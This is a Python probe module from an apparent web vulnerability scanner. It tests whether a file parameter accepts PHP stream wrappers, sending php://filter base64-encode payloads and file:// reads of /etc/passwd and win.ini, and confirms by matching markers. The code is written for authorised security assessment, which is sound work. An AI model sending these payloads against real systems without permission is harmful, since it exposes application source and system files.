"""A file parameter that accepts a PHP stream wrapper reads the app's source.

`check_lfi_traversal_probe` asks a *nonexistent* marker for status/body deltas
and never confirms.  This probe asks a different question: does the parameter
accept `php://filter`, which makes PHP base64-encode a real file before
returning it?  The answer is checkable without reading a sensitive path — the
target is the application's own script, and the oracle is the decoded blob
starting with `<?php`.

Only three wrapper spellings are sent, all with `convert.base64-encode`, which
turns a file read into printable text.  `data://`, `expect://` and `phar://`
are deliberately absent: the first needs `allow_url_include`, the second
executes, and the third needs an uploaded archive.

A filter that blocks `php://` can still accept `file://`, and a validator that
matches a filename prefix (`file*`) accepts it by construction.  Two read-only
file spellings are therefore sent after the wrappers: `/etc/passwd` on Unix
(marker `root:`) and `C:/Windows/win.ini` on Windows (marker `[fonts]`).  The
baseline must not already contain the marker, so a page that prints the file
for every request cannot confirm.  A profile may replace the list with
``settings.file_read_paths`` (objects with ``path`` and ``marker``).  GET only;
at most six requests; the decoded blob is measured, never stored.

The resource defaults to the route's own script.  A front controller that
includes itself would recurse (PracticeA's ``fi/`` page is one), so a profile may
name a different real file with ``settings.file_resource``.  The baseline and
all three payloads use that one name, which keeps the comparison honest: a
baseline blob from the same resource is still rejected below.
"""
from __future__ import annotations

import base64
import binascii
import re
import urllib.parse

from app.capabilities.base import Context, Result, text

NAME = "lfi_wrapper_probe"
CATEGORY = "INPVAL"
MODE = "probe"
ANONYMOUS = True

_BLOB = re.compile(r"[A-Za-z0-9+/]{20,}={0,2}")
_PARAM_HINTS = ("file", "page", "path", "template", "doc", "view", "include",
                "load", "read", "src", "lang", "module")
_FILE_READS = (
    ("/etc/passwd", "root:"),
    ("C:/Windows/win.ini", "[fonts]"),
)


def _file_reads(ctx: Context) -> list[tuple[str, str]]:
    raw = ctx.setting("file_read_paths") or []
    if isinstance(raw, dict):
        raw = [raw]
    out: list[tuple[str, str]] = []
    for item in raw if isinstance(raw, list) else []:
        if isinstance(item, dict):
            path = str(item.get("path") or "").strip()
            marker = str(item.get("marker") or "").strip()
        else:
            path, marker = str(item).strip(), ""
        if path:
            out.append((path, marker))
    return out or list(_FILE_READS)


def _param(ctx: Context) -> str:
    raw = ctx.setting("file_params") or []
    if isinstance(raw, str):
        raw = [raw]
    names = [str(p) for p in raw if str(p)]
    if not names:
        for row in ctx.routes:
            if str(row.get("method") or "GET").upper() != "GET":
                continue
            param = str(row.get("param") or "")
            if param:
                names.append(param)
    if not names:
        names = [k for k, _ in urllib.parse.parse_qsl(
            urllib.parse.urlsplit(ctx.base_url).query, keep_blank_values=True)]
    lowered = [n for n in names if any(h in n.lower() for h in _PARAM_HINTS)]
    return (lowered or names or [""])[0]


def _with_param(url: str, name: str, value: str) -> str:
    parts = urllib.parse.urlsplit(url)
    query = [(k, v) for k, v in urllib.parse.parse_qsl(
        parts.query, keep_blank_values=True) if k != name]
    query.append((name, value))
    return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path,
                                    urllib.parse.urlencode(query), ""))


def _php_source(body: str) -> str:
    """Return the first base64 blob that decodes to a PHP source header."""
    for match in _BLOB.finditer(body):
        blob = match.group(0)
        try:
            raw = base64.b64decode(blob + "=" * (-len(blob) % 4))
        except (ValueError, binascii.Error):
            continue
        head = raw[:80].lstrip()
        if head.startswith(b"<?php") or head.startswith(b"<?="):
            return blob[:24] + "…"
    return ""


def _page_url(ctx: Context) -> str:
    """The page that owns the include, not necessarily the origin."""
    raw = str(ctx.setting("file_path") or ctx.route("lfi") or "").strip()
    if not raw:
        return ctx.base_url
    if raw.lower().startswith(("http://", "https://")):
        return raw
    return ctx.url(raw)


def run(ctx: Context) -> list[Result]:
    param = _param(ctx)
    if not param:
        return [Result(
            NAME, CATEGORY, "blocked",
            "No file-shaped parameter is available",
            "profile.routes needs a GET row with a param, or "
            "settings.file_params, or a query string on the base URL")]
    base = _page_url(ctx)
    script = urllib.parse.urlsplit(base).path.rsplit("/", 1)[-1] or "index.php"
    if not script.endswith(".php"):
        script = "index.php"
    resource = str(ctx.setting("file_resource") or "").strip() or script
    stem = resource.rsplit(".", 1)[0] if "." in resource else resource
    baseline = ctx.get(_with_param(base, param, resource))
    baseline_status = int(baseline.get("status") or 0)
    if baseline_status == 0:
        return [Result(
            NAME, CATEGORY, "blocked", "The baseline request failed",
            f"{param}: {baseline.get('error') or 'no response'}")]
    baseline_marker = _php_source(text(baseline))
    baseline_body = text(baseline)

    payloads = (
        ("direct", f"php://filter/convert.base64-encode/resource={resource}"),
        ("parent", f"php://filter/convert.base64-encode/resource=../{resource}"),
        ("no-extension",
         f"php://filter/convert.base64-encode/resource={stem}"),
    )
    seen: list[str] = []
    for label, payload in payloads:
        response = ctx.get(_with_param(base, param, payload))
        status = int(response.get("status") or 0)
        body = text(response)
        marker = _php_source(body)
        seen.append(f"{label}={status}{' [php source]' if marker else ''}")
        if status == 0 or not marker:
            continue
        if baseline_marker and marker == baseline_marker:
            continue  # the page already carried the blob; not the wrapper
        return [Result(
            NAME, CATEGORY, "confirmed",
            "The file parameter accepts a PHP stream wrapper and returns source",
            f"parameter={param!r}; baseline={baseline_status} "
            f"(php-source={bool(baseline_marker)}); " + "; ".join(seen)
            + f"; the wrapper returned a base64 blob that decodes to a PHP "
              f"source header ({marker}), so the value reaches the filesystem "
              "reader instead of a template name",
            url=_with_param(base, param, payload), status=status,
            raw={"parameter": param, "payload": payload})]

    for path, marker in _file_reads(ctx):
        payload = "file://" + ("" if path.startswith("/") else "/") + path
        response = ctx.get(_with_param(base, param, payload))
        status = int(response.get("status") or 0)
        body = text(response)
        hit = bool(marker) and marker in body
        seen.append(f"file={path}={status}{' [read]' if hit else ''}")
        if status == 0 or not hit or marker in baseline_body:
            continue
        return [Result(
            NAME, CATEGORY, "confirmed",
            "The file parameter returns an arbitrary local file through file://",
            f"parameter={param!r}; baseline={baseline_status}; " + "; ".join(seen)
            + f"; the response contains {marker!r} from {path}, so the value "
              "reaches the filesystem reader through a URL wrapper instead of "
              "a template name",
            url=_with_param(base, param, payload), status=status,
            raw={"parameter": param, "payload": payload,
                 "file": path})]

    return [Result(
        NAME, CATEGORY, "negative",
        "The parameter did not return source or a local file through a wrapper",
        f"parameter={param!r}; baseline={baseline_status}; " + "; ".join(seen)
        + "; a wrapper that is filtered, disabled or resolved as a literal "
          "path produces no decodable source blob and no file marker",
        url=base, status=baseline_status)]
